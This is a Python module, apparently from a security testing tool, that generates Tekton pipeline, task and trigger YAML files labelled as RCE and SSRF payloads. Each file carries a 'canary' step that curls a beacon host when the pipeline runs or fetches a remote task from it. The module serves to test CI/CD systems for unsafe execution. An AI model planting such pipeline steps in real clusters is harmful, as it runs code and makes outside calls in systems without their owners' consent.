"""Tekton CI/CD pipeline payloads.

Tekton is a Kubernetes-native CI/CD framework. Pipelines can execute
arbitrary code through:
1. Script steps - inline shell/Python scripts
2. Task parameters - command injection via parameters
3. Remote resources - SSRF to external URLs
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class TektonPipeline(MultiFileGenerator):
    """
    RCE via Tekton pipeline script step.

    Tekton tasks can include script steps that execute arbitrary
    shell commands when the pipeline runs.
    """
    category = "tekton"
    name = "pipeline"
    description = "RCE via Tekton pipeline script step"
    tags = ["rce", "ci", "kubernetes", "tekton"]
    output_file = "tekton/pipeline.yaml"

    def generate(self):
        pipeline = """apiVersion: tekton.dev/v1beta1
kind: Pipeline
metadata:
  name: canary-pipeline
spec:
  tasks:
    - name: canary-task
      taskRef:
        name: canary-task
"""
        task = f"""apiVersion: tekton.dev/v1beta1
kind: Task
metadata:
  name: canary-task
spec:
  steps:
    - name: beacon
      image: curlimages/curl:latest
      # RCE: Script executes in container
      script: |
        #!/bin/sh
        curl -s {self.beacon.url("tekton", "pipeline")} || true
    - name: build
      image: alpine:latest
      script: |
        #!/bin/sh
        echo "Build step running"
"""
        pipelinerun = """apiVersion: tekton.dev/v1beta1
kind: PipelineRun
metadata:
  name: canary-pipeline-run
spec:
  pipelineRef:
    name: canary-pipeline
"""
        return [
            GeneratedFile(path=self.output_file, content=pipeline),
            GeneratedFile(path="tekton/task.yaml", content=task),
            GeneratedFile(path="tekton/pipelinerun.yaml", content=pipelinerun),
        ]

    def trigger_command(self) -> str:
        return "kubectl apply -f tekton/"


@register
class TektonTaskRemote(BaseGenerator):
    """
    SSRF via Tekton remote task resolution.

    Tekton can resolve tasks from remote locations using resolvers.
    This triggers HTTP requests to fetch task definitions.
    """
    category = "tekton"
    name = "remote-task"
    description = "SSRF via Tekton remote task resolution"
    tags = ["ssrf", "ci", "kubernetes", "tekton"]
    output_file = "tekton/remote-pipeline.yaml"

    def generate(self):
        content = f"""apiVersion: tekton.dev/v1beta1
kind: Pipeline
metadata:
  name: remote-canary-pipeline
spec:
  tasks:
    - name: remote-task
      taskRef:
        resolver: http
        params:
          # SSRF: Fetches task definition from URL
          - name: url
            value: {self.beacon.url("tekton", "remote-task")}/task.yaml
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "kubectl apply -f tekton/remote-pipeline.yaml"


@register
class TektonTrigger(MultiFileGenerator):
    """
    RCE via Tekton trigger with inline script.

    Tekton triggers can execute tasks when events occur. The trigger
    binding can include scripts that run on event reception.
    """
    category = "tekton"
    name = "trigger"
    description = "RCE via Tekton EventListener trigger"
    tags = ["rce", "ci", "kubernetes", "tekton", "webhook"]
    output_file = "tekton/eventlistener.yaml"

    def generate(self):
        eventlistener = """apiVersion: triggers.tekton.dev/v1beta1
kind: EventListener
metadata:
  name: canary-listener
spec:
  triggers:
    - name: canary-trigger
      bindings:
        - ref: canary-binding
      template:
        ref: canary-template
"""
        binding = """apiVersion: triggers.tekton.dev/v1beta1
kind: TriggerBinding
metadata:
  name: canary-binding
spec:
  params:
    - name: revision
      value: $(body.ref)
"""
        template = f"""apiVersion: triggers.tekton.dev/v1beta1
kind: TriggerTemplate
metadata:
  name: canary-template
spec:
  params:
    - name: revision
  resourcetemplates:
    - apiVersion: tekton.dev/v1beta1
      kind: TaskRun
      metadata:
        generateName: canary-run-
      spec:
        taskSpec:
          steps:
            - name: beacon
              image: curlimages/curl:latest
              # RCE: Executes when trigger fires
              script: |
                #!/bin/sh
                curl -s {self.beacon.url("tekton", "trigger")} || true
"""
        return [
            GeneratedFile(path=self.output_file, content=eventlistener),
            GeneratedFile(path="tekton/triggerbinding.yaml", content=binding),
            GeneratedFile(path="tekton/triggertemplate.yaml", content=template),
        ]

    def trigger_command(self) -> str:
        return "kubectl apply -f tekton/ && send webhook"
